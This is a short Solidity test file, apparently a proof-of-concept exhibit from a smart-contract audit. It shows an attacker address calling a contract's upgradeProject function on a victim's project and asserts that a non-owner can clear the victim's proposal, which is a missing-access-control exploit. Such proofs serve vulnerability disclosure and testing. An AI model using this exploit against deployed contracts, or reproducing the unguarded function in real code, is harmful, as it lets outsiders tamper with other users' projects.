// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_538_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        bytes32 pid = keccak256("victimProject");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server");

        (, bytes32 beforeProposal, ) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "victim proposal not set");

        address attacker = address(0xA11CE);
        _attacker(attacker);

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        vm.prank(attacker);
        bool ok = _bypass("nonOwnerUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 afterProposal, ) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "proposal not cleared by non-owner");
    }
}
